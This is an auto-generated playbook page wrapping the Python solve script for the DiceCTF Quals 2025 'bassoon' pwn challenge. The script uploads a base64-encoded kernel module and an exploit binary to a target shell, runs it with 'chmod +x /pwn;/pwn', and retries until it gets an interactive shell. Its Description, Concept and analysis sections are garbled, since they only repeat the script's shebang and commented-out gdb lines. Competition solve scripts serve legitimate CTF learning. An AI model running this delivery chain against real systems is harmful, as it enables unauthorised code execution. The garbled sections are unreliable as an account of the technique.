# bassoon

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-27EF359726CFAA01`
> Repository: dicegang/dicectf-quals-2025-challenges
> Original path: pwn/bassoon/solve.py
> Source: https://github.com/dicegang/dicectf-quals-2025-challenges/blob/0dc2f550a9c7666f11c4fa85efb313292dd518df/pwn/bassoon/solve.py
> License: GPL
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Dicectf Quals 2025 Challenges
**Difficulty:** 

## Description

!/usr/bin/env python3 #gdb.attach(r, gdbscript=""" #""")

## Concept

!/usr/bin/env python3 #gdb.attach(r, gdbscript=""" #""")

## Objective

Use the documented bassoon script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- bassoon
- binary_exploitation
- Python

## Tools

python, pwntools, gdb

## Phases

### analysis: Review the documented script

!/usr/bin/env python3 #gdb.attach(r, gdbscript=""" #""")

**Expected:** The script's inputs and assumptions match the target.

### exploitation: bassoon

Run the documented bassoon script with challenge-specific values.

```python
#!/usr/bin/env python3

from pwn import *
import base64

serv = "localhost"
port = 5000

def conn():
    if args.REMOTE:
        r = remote(serv, port)
    else:
        if args.GDB:
            r = process("gdb")
            sleep(0.3)
            r.sendline("so plain")
            #gdb.attach(r, gdbscript="""
            #""")
        else:
            r = process("./run")
    return r

r = None

def new():
    global r
    r = conn()
    pl = base64.b64encode(open("kfunc.ko", "rb").read())
    r.sendlineafter(b"#", b"cat/kfunc.ko")
    for i in range(0, len(pl), 0x100):
        r.sendlineafter(b">", pl[i:i+0x100])
    r.sendlineafter(b">", b"EOF")
    pl = base64.b64encode(open("pwn", "rb").read())
    r.sendlineafter(b"#", b"cat/pwn;chmod +x /pwn;/pwn")
    for i in range(0, len(pl), 0x100):
        r.sendlineafter(b">", pl[i:i+0x100])
    r.sendlineafter(b">", b"EOF")
    r.interactive()

def main():
    global r
    #new()
    #exit()
    #pl = base64.b64encode(open("pwn", "rb").read())
    #r.sendlineafter(b"$", b"cat/tmp/pwn;chmod +x /tmp/pwn;/tmp/pwn")
    #for i in range(0, len(pl), 0x100):
    #    r.sendlineafter(b">", pl[i:i+0x100])
    #r.sendlineafter(b">", b"EOF")
    done = 0
    for i in range(0x10):
        print(f"trial {i}")
        r = conn()
        #r.sendlineafter(b"#", "/pwn")
        try:
            pl = base64.b64encode(open("kfunc.ko", "rb").read())
            r.sendlineafter(b"#", b"cat/kfunc.ko")
            for i in range(0, len(pl), 0x100):
                r.sendlineafter(b">", pl[i:i+0x100])
            r.sendlineafter(b">", b"EOF")
            pl = base64.b64encode(open("pwn", "rb").read())
            r.sendlineafter(b"#", b"cat/pwn;chmod +x /pwn;/pwn")
            for i in range(0, len(pl), 0x100):
                r.sendlineafter(b">", pl[i:i+0x100])
            r.sendlineafter(b">", b"EOF")

            dat = r.recvuntil(b"theap =", timeout=5)
            if dat:
                r.interactive()
                done = 1
            else:
                r.close()
        except:
            r.close()
            pass
        if done:
            break

if __name__ == "__main__":
    main()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `dicegang/dicectf-quals-2025-challenges`
- Path: `pwn/bassoon/solve.py`
- Commit: `0dc2f550a9c7666f11c4fa85efb313292dd518df`
- URL: https://github.com/dicegang/dicectf-quals-2025-challenges/blob/0dc2f550a9c7666f11c4fa85efb313292dd518df/pwn/bassoon/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
